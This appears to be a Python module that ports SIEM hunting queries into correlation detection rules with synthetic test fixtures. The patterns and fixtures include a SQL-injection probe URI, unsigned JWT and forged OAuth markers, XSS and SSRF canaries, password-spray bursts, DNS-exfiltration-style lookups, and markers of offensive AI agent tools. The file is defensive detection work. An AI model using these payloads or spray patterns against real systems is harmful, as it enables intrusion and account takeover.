    def zprobe(s, uri="/q?id=1%20union%20select%201", src="203.0.113.66"):
        return zk("http", s, id__orig_h=src, id__resp_h="10.0.0.5", id__resp_p=80, method="GET", host="shop.test", uri=uri, status_code=404,
                  user_agent="Mozilla/5.0")
    def zcall(s, dst="203.0.113.66", port=28001, state="SF"):
        return zk("conn", s, id__orig_h="10.0.0.5", id__resp_h=dst, id__resp_p=port, proto="tcp", conn_state=state, history="ShADadFf")
    out.append(dict(unit="ZEEK-B-CALLBACK", ref=ZB + "callback-to-prober.zeek:30-45,70-101", anchor="const prober_min_requests: count = 3", rules=[
        own("TD_ZEEK_B_CALLBACK_PROBE", "Payload request from an outside address to an inside server (Zeek http.log)", "INFO", "T1190", zeek_ls,
            {"probe": [[c("uri", ["re"], payload_uri), c("id.resp_h", ["cidr", "expand"], *HOME)]],
             "inside": [[c("id.orig_h", ["cidr", "expand"], *HOME)]], "proxied": [[c("proxied", ["re"], ".")]]},
            "probe and not inside and not proxied", None, desc=quiet, refs=[ZB + "main.zeek:34-37,50-53"]),
        dict(id="TD_ZEEK_B_CALLBACK_PROBER", title="Outside address sent three or more payload requests to inside servers in an hour", sev="LOW", attack="T1190",
             corr={"type": "event_count", "rules": ["TD_ZEEK_B_CALLBACK_PROBE"], "group_by": ["id.orig_h"], "timespan": "1h", "gte": 3}),
        own("TD_ZEEK_B_CALLBACK_CONNECT", "Inside host completed a connection to an outside address (Zeek conn.log)", "INFO", "T1071", zeek_ls,
            {"conn": [[c("conn_state", ["cased"], *ESTABLISHED), c("id.orig_h", ["cidr", "expand"], *HOME)]],
             "inside_dst": [[c("id.resp_h", ["cidr", "expand"], *HOME)]], "ignored": [[c("id.resp_p", ["num"], "25", "53", "123")]]},
            "conn and not inside_dst and not ignored", None, desc=quiet),
        dict(id="TD_ZEEK_B_CALLBACK", title="Server connected to an outside address that had sent it payload requests", sev="HIGH", attack="T1071",
             desc="Servers are --home-net (upstream: server_nets, off until set). Ports 25, 53 and 123 are left out on any protocol (upstream: 25/tcp, 53, 123/udp).",
             corr={"type": "temporal_ordered", "rules": ["TD_ZEEK_B_CALLBACK_PROBER", "TD_ZEEK_B_CALLBACK_CONNECT"], "group_by": ["prober"],
                   "aliases": {"prober": {"TD_ZEEK_B_CALLBACK_PROBER": "id.orig_h", "TD_ZEEK_B_CALLBACK_CONNECT": "id.resp_h"}}, "timespan": "1h"})],
        fixtures=[(["TD_ZEEK_B_CALLBACK", "TD_ZEEK_B_CALLBACK_PROBER", "TD_ZEEK_B_CALLBACK_PROBE", "TD_ZEEK_B_CALLBACK_CONNECT"],
                   burst(3, lambda i, s: zprobe(s), step=10) + [zcall(600)]),
                  (["TD_ZEEK_B_CALLBACK_PROBE", "TD_ZEEK_B_CALLBACK_CONNECT"], burst(2, lambda i, s: zprobe(s), step=10) + [zcall(600)]),
                  (["TD_ZEEK_B_CALLBACK_PROBER", "TD_ZEEK_B_CALLBACK_PROBE", "TD_ZEEK_B_CALLBACK_CONNECT"],
                   burst(3, lambda i, s: zprobe(s), step=10) + [zcall(600, dst="203.0.113.67")]),
                  (["TD_ZEEK_B_CALLBACK_PROBER", "TD_ZEEK_B_CALLBACK_PROBE"], burst(3, lambda i, s: zprobe(s), step=10) + [zcall(600, port=25)]),
                  ([], [zprobe(0, uri="/index.html"), zcall(600, state="S0")])]))

    # U18: an address with >= 100 failed sign-ins over >= 20 users also signs in
    # successfully (upstream joins on IPAddress over 30 days, no order).
    si_ls = {"product": "azure", "service": "signinlogs"}
    def signin(s, user, code, ip="203.0.113.50"):
        return az(s, "SignInLogs", operationName="Sign-in activity", resourceId="/tenants/t/providers/Microsoft.aadiam", resultType=str(code),
                  callerIpAddress=ip, properties={"userPrincipalName": user, "ipAddress": ip, "userAgent": "python-requests/2.32.3", "status": {"errorCode": code}})
    si = [[c("category", ["cased"], "SignInLogs", "NonInteractiveUserSignInLogs")]]
    out.append(dict(unit="U18", ref=GSH + "06-a-spray-that-ends-in-a-successful-sign-in.kql:7-15", anchor="| where Failures >= 100 and TargetedUsers >= 20", rules=[
        own("TD_SIEM_U18_FAIL", "Failed Entra sign-in", "INFO", "T1110.003", si_ls, {"si": si, "ok": [[c("ResultType", [], "0")]]}, "si and not ok", None, desc=quiet),
        own("TD_SIEM_U18_OK", "Successful Entra sign-in", "INFO", "T1078.004", si_ls, {"si": si, "ok": [[c("ResultType", [], "0")]]}, "si and ok", None, desc=quiet),
        dict(id="TD_SIEM_U18_FAILURES", title="100 or more failed sign-ins from one address in 30 days", sev="LOW", attack="T1110.003",
             corr={"type": "event_count", "rules": ["TD_SIEM_U18_FAIL"], "group_by": ["IPAddress"], "timespan": "30d", "gte": 100}),
        dict(id="TD_SIEM_U18_USERS", title="Failed sign-ins for 20 or more users from one address in 30 days", sev="LOW", attack="T1110.003",
             corr={"type": "value_count", "rules": ["TD_SIEM_U18_FAIL"], "group_by": ["IPAddress"], "field": "UserPrincipalName", "timespan": "30d", "gte": 20}),
        dict(id="TD_SIEM_U18", title="Password spray from one address (100 or more failures over 20 or more users) and a successful sign-in from it", sev="HIGH",
             attack="T1078.004",
             corr={"type": "temporal", "rules": ["TD_SIEM_U18_FAILURES", "TD_SIEM_U18_USERS", "TD_SIEM_U18_OK"], "group_by": ["IPAddress"], "timespan": "30d"})],
        fixtures=[(["TD_SIEM_U18", "TD_SIEM_U18_FAILURES", "TD_SIEM_U18_USERS", "TD_SIEM_U18_FAIL", "TD_SIEM_U18_OK"],
                   [signin(0, "victim@contoso.com", 0)] + burst(100, lambda i, s: signin(s, f"u{i % 20}@contoso.com", 50126), start=60, step=6)),
                  (["TD_SIEM_U18_FAILURES", "TD_SIEM_U18_FAIL", "TD_SIEM_U18_OK"],
                   burst(100, lambda i, s: signin(s, f"u{i % 19}@contoso.com", 50126), step=6) + [signin(700, "victim@contoso.com", 0)]),  # 19 users
                  (["TD_SIEM_U18_FAILURES", "TD_SIEM_U18_USERS", "TD_SIEM_U18_FAIL", "TD_SIEM_U18_OK"],
                   burst(100, lambda i, s: signin(s, f"u{i % 20}@contoso.com", 50126), step=6) + [signin(700, "victim@contoso.com", 0, ip="198.51.100.4")]),
                  (["TD_SIEM_U18_FAIL"], [signin(0, "u1@contoso.com", 50126)]),
                  (["TD_SIEM_U18_OK"], [signin(0, "u1@contoso.com", 0)])]))

    # U19 (second branch): an address with service principal secret failures
    # (AADSTS7000215, 7000222) and a service principal success in 14 days.
    def spres(s, code, ip="203.0.113.50", sp="sp-1"):
        return az(s, "ServicePrincipalSignInLogs", operationName="Sign-in activity", resourceId="/tenants/t/providers/Microsoft.aadiam",
                  resultType=str(code), callerIpAddress=ip, properties={"appId": "app-1", "servicePrincipalId": sp, "ipAddress": ip, "status": {"errorCode": code}})
    spsel = [[c("category", ["cased"], "ServicePrincipalSignInLogs")]]
    out.append(dict(unit="U19", ref=GSH + "07-service-principal-secret-failures-then-success.kql:10-16", anchor='Failures=countif(ResultType in ("7000215", "7000222"))',
                    rules=[
        own("TD_SIEM_U19_SECRET_FAIL", "Service principal sign-in failed with an invalid or expired secret", "INFO", "T1110.001", si_ls,
            {"sp": spsel, "code": [[c("ResultType", [], "7000215", "7000222")]]}, "sp and code", None, desc=quiet),
        own("TD_SIEM_U19_SP_OK", "Successful service principal sign-in", "INFO", "T1078.004", si_ls,
            {"sp": spsel, "code": [[c("ResultType", [], "0")]]}, "sp and code", None, desc=quiet),
        dict(id="TD_SIEM_U19_FAIL_AND_OK", title="Service principal secret failures and a service principal success from one address", sev="MEDIUM", attack="T1078.004",
             desc="Upstream counts both over 14 days per address, in any order and for any service principals.",
             corr={"type": "temporal", "rules": ["TD_SIEM_U19_SECRET_FAIL", "TD_SIEM_U19_SP_OK"], "group_by": ["IPAddress"], "timespan": "14d"})],
        fixtures=[(["TD_SIEM_U19_FAIL_AND_OK", "TD_SIEM_U19_SECRET_FAIL", "TD_SIEM_U19_SP_OK"], [spres(0, 7000215), spres(3600, 0, sp="sp-2")]),
                  (["TD_SIEM_U19_SECRET_FAIL", "TD_SIEM_U19_SP_OK"], [spres(0, 7000222), spres(3600, 0, ip="198.51.100.4")]),
                  (["TD_SIEM_U19_SECRET_FAIL", "TD_SIEM_U19_SP_OK"], [spres(0, 7000222), spres(15 * 86400, 0)]),
                  ([], [spres(0, 7000112)])]))

    # U38: ARTEX norma page reads next to the enrichment probe (hunt 23), sign-ups
    # from a source that reads many paths (hunt 27), and an MFA prompt to a
    # scripted client followed by a success (hunt 26).
    static_ext = r"(?i)\.(js|mjs|css|map|png|jpg|jpeg|gif|svg|webp|ico|woff|woff2|ttf|otf|eot|wasm|mp4|webm|mp3)$"
    register = r"(?i)/(register|registration|signup|sign-up|sign_up|join|users/new|account/create|auth/register|api/users)(?:[/?]|$)"
    agent_client = [[c("userAgent", ["contains"], "HeadlessChrome", "spa-api-recon", "aiohttp/")], [c("userAgent", [], "norma/0.4")],
                    [c("userAgent", ["startswith"], "Go-http-client/", "python-requests/", "curl/", "Python-urllib/", "python-httpx/")]]
    def sgn(s, code, ua="python-httpx/0.27", user="a@contoso.com", ip="203.0.113.50"):
        return az(s, "SignInLogs", operationName="Sign-in activity", resourceId="/tenants/t/providers/Microsoft.aadiam", resultType=str(code),
                  callerIpAddress=ip, properties={"userPrincipalName": user, "ipAddress": ip, "userAgent": ua, "status": {"errorCode": code}})
    out.append(dict(unit="U38", ref=FSH + "artex/sentinel/hunting/23-norma-page-reads-and-the-enrichment-probe.kql:15-43", anchor='UA == "Go-http-client/1.1" and Method == "GET"',
                    rules=[
        own("TD_SIEM_U38_NORMA_READ", "GET with the ARTEX WebFetch user agent norma/0.4", "INFO", "T1594", web_ls,
            {"read": [[c("cs-user-agent", ["cased"], "norma/0.4"), c("cs-method", ["cased"], "GET")]], "static": [[c("cs-uri-stem", ["re"], static_ext)]]},
            "read and not static", None, desc=quiet),
        own("TD_SIEM_U38_ENRICH", "GET with Go's default user agent Go-http-client/1.1", "INFO", "T1594", web_ls,
            {"probe": [[c("cs-user-agent", ["cased"], "Go-http-client/1.1"), c("cs-method", ["cased"], "GET")]]}, "probe", None, desc=quiet),
        dict(id="TD_SIEM_U38", title="ARTEX norma page reads and its Go enrichment probe from the same source within 30 minutes", sev="HIGH", attack="T1594",
             desc="Upstream compares the first norma read and the first probe per source and host (within 30 minutes) and also drops sources that ever "
                  "fetched a static asset or used another method; this port pairs any norma read and probe within 30 minutes per client address (a superset).",
             corr={"type": "temporal", "rules": ["TD_SIEM_U38_NORMA_READ", "TD_SIEM_U38_ENRICH"], "group_by": ["c-ip"], "timespan": "30m"})],
        fixtures=[(["TD_SIEM_U38", "TD_SIEM_U38_NORMA_READ", "TD_SIEM_U38_ENRICH"],
                   [web(0, "203.0.113.7", "/api/products", ua="norma/0.4"), web(120, "203.0.113.7", "/", ua="Go-http-client/1.1")]),
                  (["TD_SIEM_U38_NORMA_READ", "TD_SIEM_U38_ENRICH"],
                   [web(0, "203.0.113.7", "/api/products", ua="norma/0.4"), web(3600, "203.0.113.7", "/", ua="Go-http-client/1.1")]),
                  ([], [web(0, "203.0.113.7", "/app.js", ua="norma/0.4"), web(60, "203.0.113.7", "/", ua="Go-http-client/2.0")])]))
    out.append(dict(unit="U38", ref=FSH + "artex/sentinel/hunting/27-accounts-registered-by-a-probing-source.kql:14-30", anchor="| where Registrations >= 2 and Paths >= 50",
                    rules=[
        own("TD_SIEM_U38_SIGNUP", "POST to a registration path", "INFO", "T1136", web_ls,
            {"post": [[c("cs-method", ["cased"], "POST"), c("cs-uri", ["re"], register)]]}, "post", None, desc=quiet),
        own("TD_SIEM_U38_REQUEST", "Web request from a client address", "INFO", "T1595.002", web_ls, {"req": [[c("c-ip", ["re"], ".")]]}, "req", None, desc=quiet),
        dict(id="TD_SIEM_U38_SIGNUPS", title="Two or more sign-ups from one address in a day", sev="INFO", attack="T1136",
             corr={"type": "event_count", "rules": ["TD_SIEM_U38_SIGNUP"], "group_by": ["c-ip"], "timespan": "1d", "gte": 2}),
        dict(id="TD_SIEM_U38_PATHS", title="Fifty or more different paths from one address in a day", sev="INFO", attack="T1595.002",
             corr={"type": "value_count", "rules": ["TD_SIEM_U38_REQUEST"], "group_by": ["c-ip"], "field": "cs-uri-stem", "timespan": "1d", "gte": 50}),
        dict(id="TD_SIEM_U38_REGISTERED", title="Accounts registered by a probing source: two or more sign-ups and 50 or more paths from one address in a day",
             sev="MEDIUM", attack="T1136", desc="Grouped by client address over a sliding day (upstream: source and host per calendar day).",
             corr={"type": "temporal", "rules": ["TD_SIEM_U38_SIGNUPS", "TD_SIEM_U38_PATHS"], "group_by": ["c-ip"], "timespan": "1d"})],
        fixtures=[(["TD_SIEM_U38_REGISTERED", "TD_SIEM_U38_SIGNUPS", "TD_SIEM_U38_PATHS", "TD_SIEM_U38_SIGNUP", "TD_SIEM_U38_REQUEST"],
                   burst(50, lambda i, s: web(s, "203.0.113.7", f"/p{i}"), step=30) + [web(1600, "203.0.113.7", "/api/users", method="POST"),
                                                                                      web(1700, "203.0.113.7", "/register?next=/", method="POST")]),
                  (["TD_SIEM_U38_PATHS", "TD_SIEM_U38_SIGNUP", "TD_SIEM_U38_REQUEST"],
                   burst(50, lambda i, s: web(s, "203.0.113.7", f"/p{i}"), step=30) + [web(1600, "203.0.113.7", "/api/users", method="POST")]),
                  (["TD_SIEM_U38_SIGNUPS", "TD_SIEM_U38_SIGNUP", "TD_SIEM_U38_REQUEST"],
                   burst(47, lambda i, s: web(s, "203.0.113.7", f"/p{i}"), step=30) + [web(1600, "203.0.113.7", "/api/users", method="POST"),
                                                                                      web(1700, "203.0.113.7", "/register", method="POST")]),  # 49 paths
                  ([], [sgn(0, 50126)])]))
    out.append(dict(unit="U38", ref=FSH + "artex/sentinel/hunting/26-headless-browser-and-agent-clients-signing-in.kql:18-44", anchor="| where PauseMin between (1 .. 15)",
                    rules=[
        own("TD_SIEM_U38_MFA_PROMPT", "MFA prompt (50074, 50076, 50079, 500121) to a headless or scripted sign-in client", "INFO", "T1078.004", si_ls,
            {"si": si, "mfa": [[c("ResultType", [], "50074", "50076", "50079", "500121")]], "client": agent_client}, "si and mfa and client", None, desc=quiet),
        own("TD_SIEM_U38_SIGNIN_OK", "Successful Entra sign-in", "INFO", "T1078.004", si_ls,
            {"si": si, "ok": [[c("ResultType", [], "0")]]}, "si and ok", None, desc=quiet),
        dict(id="TD_SIEM_U38_MFA_RELAY", title="MFA prompt to a headless or scripted client, then a success for the same user and address within 15 minutes",
             sev="HIGH", attack="T1078.004",
             desc="Upstream keeps a pause of 1 to 15 whole minutes; this port takes any later success within 15 minutes (a superset). "
                  "The hunt's first part, every sign-in from such a client, is not ported: it is a list of sign-ins, not a detection.",
             corr={"type": "temporal_ordered", "rules": ["TD_SIEM_U38_MFA_PROMPT", "TD_SIEM_U38_SIGNIN_OK"], "group_by": ["UserPrincipalName", "IPAddress"],
                   "timespan": "15m"})],
        fixtures=[(["TD_SIEM_U38_MFA_RELAY", "TD_SIEM_U38_MFA_PROMPT", "TD_SIEM_U38_SIGNIN_OK"], [sgn(0, 50074), sgn(240, 0, ua="Mozilla/5.0")]),
                  (["TD_SIEM_U38_MFA_PROMPT", "TD_SIEM_U38_SIGNIN_OK"], [sgn(0, 50074), sgn(1200, 0)]),
                  (["TD_SIEM_U38_MFA_PROMPT", "TD_SIEM_U38_SIGNIN_OK"], [sgn(0, 50074), sgn(240, 0, user="b@contoso.com")]),
                  ([], [sgn(0, 50074, ua="Mozilla/5.0 (Windows NT 10.0)"), sgn(240, 50126)])]))

    # U41: two or more kinds of reconnaissance marker from one source against one
    # host. The kinds are upstream's case(), in order.
    kinds41 = [("CANARY", [[c("c-uri", ["contains"], "zzz-nonexistent", "zzz_nonexistent", "Notexist-xyz")]]),
               ("UNSIGNED_TOKEN", [[c("c-uri", ["contains"], "eyJhbGciOiJub25lI", "eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lI", "eyJhbGciOiJOb25lI", "eyJhbGciOiJOT05FI")]]),
               ("FORGED_OAUTH", [[c("c-uri", ["contains"], "code=AAAA", "notvalidb64")]]),
               ("SOURCE_MAP", [[c("c-uri", ["endswith"], ".js.map")]]),
               ("RUNTIME_CONFIG", [[c("c-uri", ["contains"], "/env.js", "/assets/config.json")]]),
               ("API_DOCS", [[c("c-uri", ["contains"], "format=openapi", "swagger")]]),
               ("RECOVERY", [[c("c-uri", ["contains"], "GeneratePasswordResetToken", "ValidateUserName", "forgot_password")]])]
    u41 = []
    for n, (name, sel) in enumerate(kinds41):
        sels = {"kind": sel}
        if n:
            sels["earlier"] = [alt for k in range(n) for alt in kinds41[k][1]]
        u41.append(own(f"TD_SIEM_U41_{name}", f"Proxy request with an application reconnaissance marker ({name.lower().replace('_', ' ')})", "INFO", "T1595.002",
                       {"category": "proxy"}, sels, "kind and not earlier" if n else "kind", None, desc=quiet))
    u41.append(dict(id="TD_SIEM_U41", title="Two or more kinds of application reconnaissance marker from one source against one host", sev="MEDIUM", attack="T1595.002",
                    desc="Upstream also reports a single not-found canary or unsigned token, which TD_WEB_* and IOC rules already match.",
                    corr={"type": "value_count", "rules": [r["id"] for r in u41], "group_by": ["c-ip", "cs-host"], "field": "_rule", "timespan": "30d", "gte": 2}))
    def prox(s, url, ip="10.0.0.9"):
        return {"fmt": "squid", "file": "access.log", "line": f"{SIEM_T0 + s:.3f}    120 {ip} TCP_MISS/200 512 GET {url} - HIER_DIRECT/203.0.113.30 text/html"}
    out.append(dict(unit="U41", ref=FSH + "artex/sentinel/hunting/04-application-reconnaissance-in-web-logs.kql:7-24", anchor="| where array_length(Markers) >= 2",
                    rules=u41, fixtures=[
        (["TD_SIEM_U41", "TD_SIEM_U41_SOURCE_MAP", "TD_SIEM_U41_API_DOCS"], [prox(0, "http://app.example/static/main.js.map"), prox(60, "http://app.example/swagger/index.html")]),
        (["TD_SIEM_U41", "TD_SIEM_U41_CANARY", "TD_SIEM_U41_UNSIGNED_TOKEN", "TD_SIEM_U41_FORGED_OAUTH", "TD_SIEM_U41_RUNTIME_CONFIG", "TD_SIEM_U41_RECOVERY"],
         [prox(0, "http://app.example/zzz-nonexistent-1"), prox(1, "http://app.example/x?t=eyJhbGciOiJub25lIn0"), prox(2, "http://app.example/cb?code=AAAA"),
          prox(3, "http://app.example/env.js"), prox(4, "http://app.example/forgot_password")]),
        (["TD_SIEM_U41_SOURCE_MAP", "TD_SIEM_U41_API_DOCS"], [prox(0, "http://app.example/static/main.js.map"), prox(60, "http://other.example/swagger/index.html")]),
        (["TD_SIEM_U41_SOURCE_MAP"], [prox(0, "http://app.example/a.js.map"), prox(60, "http://app.example/b.js.map")]),  # one kind twice
        ([], [prox(0, "http://app.example/index.html")])]))

    # EVE-SUBDOMAINS: one inside host looks up 50 or more different names under one
    # parent domain (the last two labels).
    def dnsq(i, s, name, src="10.5.0.30"):
        return ev(s, "dns", src_ip=src, src_port=20000 + i, dest_ip="10.5.0.53", dest_port=53, proto="UDP",
                  dns={"type": "query", "id": i + 1, "rrname": name, "rrtype": "A", "tx_id": 0})
    out.append(dict(unit="EVE-SUBDOMAINS", ref="general/suricata-eve/eve_hunts.py:75-77,134-162", anchor='help="different names under one parent domain (50)"',
                    refs=["tests/eve/run_tests.py:100-113"], rules=[
        own("TD_EVE_SUBDOMAINS_QUERY", "DNS query from an inside host (Suricata EVE)", "INFO", "T1071.004", suri_ls,
            {"q": [[c("event_type", ["cased"], "dns"), c("dns.type", ["cased"], "query", "request"), c("src_ip", ["cidr", "expand"], *HOME)]]}, "q", None, desc=quiet),
        dict(id="TD_EVE_SUBDOMAINS", title="Inside host looked up 50 or more different names under one parent domain", sev="LOW", attack="T1071.004",
             desc="The parent is the last two labels (no public-suffix logic, as upstream). Names are counted as logged (upstream lowercases). Upstream reads "
                  "the whole input; the window here is 30 days.",
             corr={"type": "value_count", "rules": ["TD_EVE_SUBDOMAINS_QUERY"], "group_by": ["src_ip", "QueryParent"], "field": "QueryName", "timespan": "30d", "gte": 50})],
        # Cases transcribed from tests/eve/run_tests.py:100-113 (names and counts as upstream builds them).
        fixtures=[(["TD_EVE_SUBDOMAINS", "TD_EVE_SUBDOMAINS_QUERY"], [dnsq(k, k, f"d{k:03d}a9f3c1.exfil-example.net") for k in range(60)]),
                  (["TD_EVE_SUBDOMAINS_QUERY"], [dnsq(k, k, f"{('www', 'api', 'cdn', 'img', 'mail')[k % 5]}.shop-example.net", src="10.5.0.31") for k in range(60)]),
                  (["TD_EVE_SUBDOMAINS_QUERY"], [dnsq(k, k, f"h{k:03d}.cdn-example.net", src="10.5.0.32") for k in range(40)]),
                  (["TD_EVE_SUBDOMAINS_QUERY"], [dnsq(k, k, f"www.site{k:03d}-example.net", src="10.5.0.33") for k in range(60)]),
                  ([], [dnsq(k, k, f"d{k:03d}a9f3c1.exfil-example.net", src="203.0.113.30") for k in range(60)])]))

    return out + siem_ports_u46() + siem_ports_listeners()


def siem_ports_u46():
    """U46: single-event literals from the framework hunts that no pack rule or IOC matches."""
    proc, fev = {"category": "process_creation"}, {"category": "file_event"}
    webs, prx = {"category": "webserver"}, {"category": "proxy"}
    ip = "203.0.113.7"

    def ends(*names):  # KQL FileName: the basename after either separator
        return [s + n for n in names for s in ("/", "\\")]

    def p1(s, cmd, image="/usr/bin/python3", pcmd="/bin/bash", pimg="/usr/bin/bash"):
        return winx(s, 1, {"Image": image, "CommandLine": cmd, "ParentImage": pimg, "ParentCommandLine": pcmd}, computer="ws1", sysmon=True)

    def f11(s, target, image="/usr/bin/python3"):
        return winx(s, 11, {"Image": image, "TargetFilename": target}, computer="ws1", sysmon=True)

    def hz(s, uri, ua="Mozilla/5.0", host="h.test", port=80, method="GET"):
        return zk("http", s, method=method, host=host, uri=uri, user_agent=ua, status_code=200, id__resp_p=port)

    out = []

    def fw(name, f):
        return FSH + name + "/sentinel/hunting/" + f

    out.append(dict(unit="U46", ref=fw("agent-zero", "01-agent-zero-on-a-host-or-exposed.kql:22-25"),
                    anchor=r'ProcessCommandLine matches regex @"/a0/(run_ui|run_tunnel)\.py"', rules=[
        own("TD_SIEM_U46_AGENT_ZERO_UI", "Agent Zero web UI started from /a0/run_ui.py", "MEDIUM", "T1588.002", proc,
            {"ui": [[c("CommandLine", ["contains", "cased"], "/a0/run_ui.py")]]}, "ui", None,
            desc="The run_tunnel.py half of the regex is in TD_PROC_CREATION_AGENT_ZERO_CONTAINER_OR_TUNNEL.")],
        fixtures=[(["TD_SIEM_U46_AGENT_ZERO_UI"], [p1(0, "python /a0/run_ui.py --port=80")]),
                  ([], [p1(0, "python /a1/run_ui.py --port=80")])]))

    out.append(dict(unit="U46", ref=fw("ares", "03-ares-markers-in-web-and-proxy-logs.kql:14-18"),
                    anchor='csMethod == "HEAD" and csUriStem =~ "/certsrv/certfnsh.asp"', rules=[
        own("TD_SIEM_U46_ARES_ESC8", "HEAD /certsrv/certfnsh.asp with no user agent in a web server log (Ares ESC8 probe)", "MEDIUM", "T1649", webs,
            {"probe": [[c("cs-method", ["cased"], "HEAD"), c("cs-uri-stem", [], "/certsrv/certfnsh.asp")]],
             "ua": [[c("cs-user-agent", ["re"], r"^(.{2,}|[^-])$")]]}, "probe and not ua", None,
            desc="Only the W3CIISLog branch: a Squid log line cannot tell an empty user agent apart from an unlogged one. "
                 "TD_SURI_3813446_NATIVE covers the same probe on Suricata and pcap records.")],
        fixtures=[(["TD_SIEM_U46_ARES_ESC8"], [web(0, ip, "/certsrv/certfnsh.asp", ua="-", method="HEAD")]),
                  ([], [web(0, ip, "/certsrv/certfnsh.asp", ua="-", method="GET")]),
                  ([], [web(0, ip, "/certsrv/certfnsh.asp", ua="curl/8.5.0", method="HEAD")])]))

    xray = ends("xray_linux_amd64", "xray_windows_amd64.exe", "xray_darwin_amd64")
    out.append(dict(unit="U46", ref=fw("autopt", "01-autopt-on-a-host.kql:16-21"),
                    anchor='FileName in~ ("xray_linux_amd64", "xray_windows_amd64.exe", "xray_darwin_amd64") and ProcessCommandLine has " ws --url "', rules=[
        own("TD_SIEM_U46_AUTOPT_XRAY", "xray web scanner started the way AutoPT runs it (ws --url)", "MEDIUM", "T1595.002", proc,
            {"xray": [[c("Image", ["endswith"], *xray), c("CommandLine", ["contains"], " ws --url ")]]}, "xray", None)],
        fixtures=[(["TD_SIEM_U46_AUTOPT_XRAY"], [p1(0, "/opt/xray_linux_amd64 ws --url http://10.0.0.5/ --json-output o.json", image="/opt/xray_linux_amd64")]),
                  ([], [p1(0, "/opt/xray_linux_amd64 version", image="/opt/xray_linux_amd64")])]))

    out.append(dict(unit="U46", ref=fw("autopt", "03-autopt-markers-in-web-and-proxy-logs.kql:15-23"),
                    anchor='"/api/docker/envs", "/api/docker/start"', rules=[
        own("TD_SIEM_U46_AUTOPT_DOCKER_START", "AutoPT console path /api/docker/start through the proxy", "LOW", "T1071.001", prx,
            {"path": [[c("c-uri", ["contains"], "/api/docker/start")]]}, "path", None,
            desc="The fourth console path; TD_PROXY_AUTOPT_CONSOLE_OR_VULHUB_FETCH has the other three. A bare path: other consoles may use it.")],
        fixtures=[(["TD_SIEM_U46_AUTOPT_DOCKER_START"], [hz(0, "/api/docker/start?env=struts2")]),
                  ([], [hz(0, "/api/docker/stop?env=struts2")])]))

    out.append(dict(unit="U46", ref=fw("autoredteam", "01-autoredteam-on-a-host.kql:27-29"),
                    anchor='FileName startswith "autoredteam_rapor_" and FileName endswith ".pdf"', rules=[
        own("TD_SIEM_U46_AUTOREDTEAM_REPORT", "AutoRedTeam PDF report written (autoredteam_rapor_*.pdf)", "MEDIUM", "T1059.004", fev,
            {"report": [[c("TargetFilename", ["re"], r"(?i)(^|[/\\])autoredteam_rapor_[^/\\]*\.pdf$")]]}, "report", None)],
        fixtures=[(["TD_SIEM_U46_AUTOREDTEAM_REPORT"], [f11(0, "/root/out/autoredteam_rapor_20261201.pdf")]),
                  ([], [f11(0, "/root/out/autoredteam_rapor_20261201.md")])]))

    blitz = r"(?i)evil-blitz\.example\.com|blitzstrike-ssrf-canary|x-blitzstrike|bs-nonexistent-|__blitz_xss__|zzblitz|blitzstrike_pollution_canary"
    out.append(dict(unit="U46", ref=fw("blitzstrike", "03-blitzstrike-markers-in-web-and-proxy-logs.kql:19-28"),
                    anchor='let Markers = @"(?i)evil-blitz', rules=[
        own("TD_SIEM_U46_BLITZSTRIKE_WEB", "Blitz Strike marker in the request path, or its pollution canary in the query", "MEDIUM", "T1595.002", webs,
            {"stem": [[c("cs-uri-stem", ["re"], blitz)]], "query": [[c("cs-uri-query", ["contains"], "blitzstrike_pollution_canary")]]}, "stem or query", None,
            desc="TD_WEB_BLITZSTRIKE_SCAN_MARKERS covers the other markers in the query, the user agents and the host."),
        own("TD_SIEM_U46_BLITZSTRIKE_PROXY", "Blitz Strike marker, marker host or recon-agent user agent through the proxy", "MEDIUM", "T1595.002", prx,
            {"url": [[c("c-uri", ["re"], blitz.replace("|blitzstrike-ssrf-canary", ""))]], "host": [[c("cs-host", [], "bs-marker.example.com")]],
             "ua": [[c("c-useragent", ["cased"], "Mozilla/5.0 (recon-agent)")]]}, "url or host or ua", None,
            desc="TD_PROXY_BLITZSTRIKE_SSRF_CANARY_OR_USER_AGENT covers the SSRF canary and user agents that contain blitzstrike.")],
        fixtures=[(["TD_SIEM_U46_BLITZSTRIKE_WEB"], [web(0, ip, "/__blitz_xss__/x")]),
                  ([], [web(0, ip, "/blitz_xss/x")]),
                  (["TD_SIEM_U46_BLITZSTRIKE_PROXY"], [hz(0, "/a?x=zzblitz")]),
                  (["TD_SIEM_U46_BLITZSTRIKE_PROXY"], [hz(0, "/", ua="Mozilla/5.0 (recon-agent)")]),
                  ([], [hz(0, "/a?x=blitzstrike-ssrf-canary", ua="Mozilla/5.0 (recon)")])]))

    out.append(dict(unit="U46", ref=fw("breachweave", "03-breachweave-markers-in-web-and-proxy-logs.kql:14-26"),
                    anchor=r'let Console = @"/api/(runtime/solvers|runtime/stream', rules=[
        own("TD_SIEM_U46_BREACHWEAVE_CONSOLE", "BreachWeave console API call through the proxy", "LOW", "T1071.001", prx,
            {"api": [[c("c-uri", ["re"], r"/api/(runtime/stream|config/providers|config/api-keys|config/host-settings|auth/settings)|/stream\?token=eyJ")]]},
            "api", None,
            desc="/api/runtime/solvers is an IOC value. Paths such as /api/auth/settings are common, so treat a match as a lead.")],
        fixtures=[(["TD_SIEM_U46_BREACHWEAVE_CONSOLE"], [hz(0, "/api/config/api-keys")]),
                  (["TD_SIEM_U46_BREACHWEAVE_CONSOLE"], [hz(0, "/api/runtime/x/stream?token=eyJhbGciOi")]),
                  ([], [hz(0, "/api/config/theme")])]))

    java = ends("java", "java.exe", "javaw.exe", "BurpSuitePro", "BurpSuitePro.exe", "BurpSuiteCommunity", "BurpSuiteCommunity.exe")
    clis = ends("claude", "claude.exe", "codex", "codex.exe", "gemini", "gemini.cmd", "opencode", "opencode.exe", "copilot", "copilot.cmd")
    burp = "/opt/BurpSuitePro/jre/bin/java -jar /opt/BurpSuitePro/burpsuite_pro.jar"
    out.append(dict(unit="U46", ref=fw("burp-ai-agent", "01-burp-ai-agent-on-a-host.kql:17-30"),
                    anchor='InitiatingProcessFileName in~ (JavaNames) and InitiatingProcessCommandLine contains "burp" and FileName in~ (CliNames)', rules=[
        own("TD_SIEM_U46_BURP_AI_AGENT_CLI", "Coding agent CLI started by Burp Suite (Burp AI Agent CLI backend)", "MEDIUM", "T1588.002", proc,
            {"cli": [[c("ParentImage", ["endswith"], *java), c("ParentCommandLine", ["contains"], "burp"), c("Image", ["endswith"], *clis)]]}, "cli", None)],
